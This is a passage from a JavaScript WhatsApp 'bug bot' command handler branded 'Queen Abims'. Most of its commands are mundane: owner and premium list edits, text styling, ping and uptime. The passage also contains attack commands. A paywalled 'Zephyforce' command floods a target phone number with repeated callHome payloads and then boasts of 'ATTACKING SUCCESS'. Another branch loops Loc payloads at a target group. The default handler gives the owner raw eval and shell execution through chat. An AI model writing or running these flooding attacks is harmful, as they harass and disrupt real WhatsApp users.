            for (let r = 0; r < 10; r++) {
                await Loc(isTarget, 90000, false);
                await delay(2000);
                await Loc(isTarget, 90000, false);
                await delay(2000);
            }
        } catch (err) {
            return reply(`\`failed to join group. maybe invalid or already joined\`.`);
        }

    } else {
        let isTarget = groupLink;
        reply(`\`success! ${command} sent to group with ID: ${groupLink}🍁\``);

        for (let r = 0; r < 10; r++) {
            await Loc(isTarget, 90000, false);
            await delay(2000);
            await Loc(isTarget, 90000, false);
            await delay(2000);
        }
    }
}
break;
case 'style': {
    if (args.length < 2) return reply('Usage: style <style_name> <text>\nExample: style fancy Hello World');

    const styleName = args[0].toLowerCase();
    const text = args.slice(1).join(' ');

    const styleMap = {
        fancy: (t) => t.split('').map(c => fancyCharMap[c] || c).join(''),
        cursive: (t) => t.split('').map(c => cursiveCharMap[c] || c).join(''),
        glitch: (t) => t.split('').map(c => glitchCharMap[c] || c).join(''),
        bubble: (t) => t.split('').map(c => bubbleCharMap[c] || c).join(''),
        // add more styles here
    };

    if (!styleMap[styleName]) {
        return reply(`Invalid style. Available styles:\n${Object.keys(styleMap).join(', ')}`);
    }

    const styledText = styleMap[styleName](text);
    reply(styledText);
    break;
}
case 'Zephyforce': 
 if (!isPremium) return reply(mess.premium)
   if (!q) return reply(`invalid = \nUsage: ${prefix + command} 234x`)
target = q.replace(/[^0-9]/g,'')+"@s.whatsapp.net"
reply(`𝘉𝘜𝘎 ${prefix+command} 𝘴𝘶𝘤𝘤𝘦𝘴𝘴𝘧𝘶𝘭𝘭𝘺 𝘴𝘦𝘯𝘵. 
𝘱𝘭𝘦𝘢𝘴𝘦 \`Wait 5mins before using another command, but if you like ban continue \``)
     for (let r = 0; r < 50; r++) {
     await callHome(target, ptcp = true)
     await callHome(target, ptcp = true)
     await callHome(target, ptcp = true)
     await callHome(target, ptcp = true)
     }
reply(`[̲̅✞̲̅]̲̅ 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 [̲̅✞̲̅]̲̅
⏤͟͟͞͞* Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*⏤͟͟͞͞ 
𝐓𝐀𝐑𝐆𝐄𝐓 : ${target}
𝐒𝐓𝐀𝐓𝐔𝐒 : 𝗦𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹 Fucked 
 `)
break;
 case 'addowner': case 'addown': {
 if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("```for Owner only```.");
    if (!args[0]) return m.reply(`Usage: ${command} 234xxx`);

    let number = qtext.replace(/[^0-9]/g, '');
    let checkNumber = await shammy.onWhatsApp(number + "@s.whatsapp.net");
    if (!checkNumber.length) return m.reply("Invalid number!");

    owner.push(number);
    Premium.push(number);
    fs.writeFileSync('./function/owner.json', JSON.stringify(owner));
    fs.writeFileSync('./function/premium.json', JSON.stringify(Premium));

    m.reply("Owner added successfully.");
}
break;
case 'delowner': case 'delown': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("Owner only.");
    if (!args[0]) return m.reply(`Usage: ${command} 234xxx`);

    let number = qtext.replace(/[^0-9]/g, '');
    owner.splice(owner.indexOf(number), 1);
    Premium.splice(Premium.indexOf(number), 1);

    fs.writeFileSync('./system/owner.json', JSON.stringify(owner));
    fs.writeFileSync('./system/premium.json', JSON.stringify(Premium));

    m.reply("Owner removed successfully.");
}
break;
case "test":
        {
          reply("```active 🌹```");
        }
        break;
case 'addpremium': case 'addprem': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("for Owner only!");
    if (!args[0]) return m.reply(`Usage: ${prefix + command} 234xxx`);

    let number = qtext.split("|")[0].replace(/[^0-9]/g, '');
    let ceknum = await shammy.onWhatsApp(number + "@s.whatsapp.net");
    if (!ceknum.length) return m.reply("Invalid number!");

    Premium.push(number);
    fs.writeFileSync('../system/premium.json', JSON.stringify(Premium));

    m.reply("Success! User added to premium.");
}
break;
case 'delpremium': case 'delprem': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("for Owner only!");
    if (!args[0]) return m.reply(`Usage: ${prefix + command} 234xxx`);

    let number = qtext.split("|")[0].replace(/[^0-9]/g, '');
    let indexPremium = Premium.indexOf(number);

    if (indexPremium !== -1) {
        Premium.splice(indexPremium, 1);
        fs.writeFileSync('../system/premium.json', JSON.stringify(Premium));
        m.reply("Success! User removed from premium.");
    } else {
        m.reply("User is not in the premium list.");
    }
}
break;
case 'public': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("```for Owner only```.");
    shammy.public = true;
    m.reply("_* Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 IS NOW ON PUBLIC MODE*_");
}
break;
case 'private': case 'self': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("```for Owner only```.");
    shammy.public = false;
    m.reply("_* Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 IS NOW ON PRIVATE MODE*_");
}
break;
case 'speedtest': case 'speed': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
let timestamp = speed()
let latensi = speed() - timestamp
         reply (`━━━━━━⛥̷⛧̶⛥̷⛧̶━━━━━━━\n\◉ 𝙷𝙴𝙻𝙻𝙾 OLOSHO ${m.pushName}\n\━━━━━⛥̷⛧̶⛥̷⛧̶━━━━━━━━\n\◈  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 s⍴ᥱᥱძ   : ${latensi.toFixed(4)} 𝐌𝐒\n\━━━━━━⛥̷⛧̶⛥̷⛧̶━━━━━━━━`); 
}
break
case 'ping': {
await shammy.sendMessage(from, { react: { text: "🥶", key: m.key } });
 if (isban) return m.reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    const start = Date.now(); // Start time for latency calculation

    try {
        // Send initial "Pinging..." message
        let sentMessage = await shammy.sendMessage(m.chat, { 
            text: 'reading...', 
            quoted: m 
        });

        // Calculate latency
        const ping = Date.now() - start;

        // Delay for a more natural feel (1.5s)
        await new Promise(resolve => setTimeout(resolve, 1500));

        // Edit the original message instead of sending a new one
        if (sentMessage?.key) { 
            await shammy.sendMessage(m.chat, { 
                edit: sentMessage.key, 
                text: `\`Pong🔫\`\n *Latency:* ${ping} *ms* ` 
            });
        }
    } catch (error) {
        console.error('❌ Error in ping command:', error);
        await shammy.sendMessage(m.chat, { 
            text: `❌ *Error:* ${error.message}`, 
            quoted: m 
        });
    }
    break;
}
case 'runtime': case 'alive': { 
await shammy.sendMessage(from, { react: { text: "🥺", key: m.key } });
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
         reply(`◈ Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 is active \n s⍴ᥱᥱძ\n : ${runtime(process.uptime())} `); 
}
break

case 'gcstatus': {
    await shammy.sendMessage(from, { react: { text: "📢", key: m.key } });
    if (!isGroup) return reply("❌ This command is for Groups only.");
    if (!isBotAdmin) return reply("❌ Bot must be an admin to use this command.");
    try {
        const gcstatusHandler = require('./lib/gcstatus');
        const args = budy.trim().split(/ +/).slice(1);
        await gcstatusHandler(shammy, from, m, args);
    } catch (e) {
        console.error("[gcstatus error]", e);
        reply(`❌ Error: ${e.message}`);
    }
    break;
}

default:
if (budy.startsWith('<')) {
if (!isCreator) return;
function Return(sul) {
sat = JSON.stringify(sul, null, 2)
bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${budy.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (budy.startsWith('>')) {
if (!isCreator) return;
try {
let evaled = await eval(budy.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
if (budy.startsWith('$')) {
if (!isCreator) return;
require("child_process").exec(budy.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})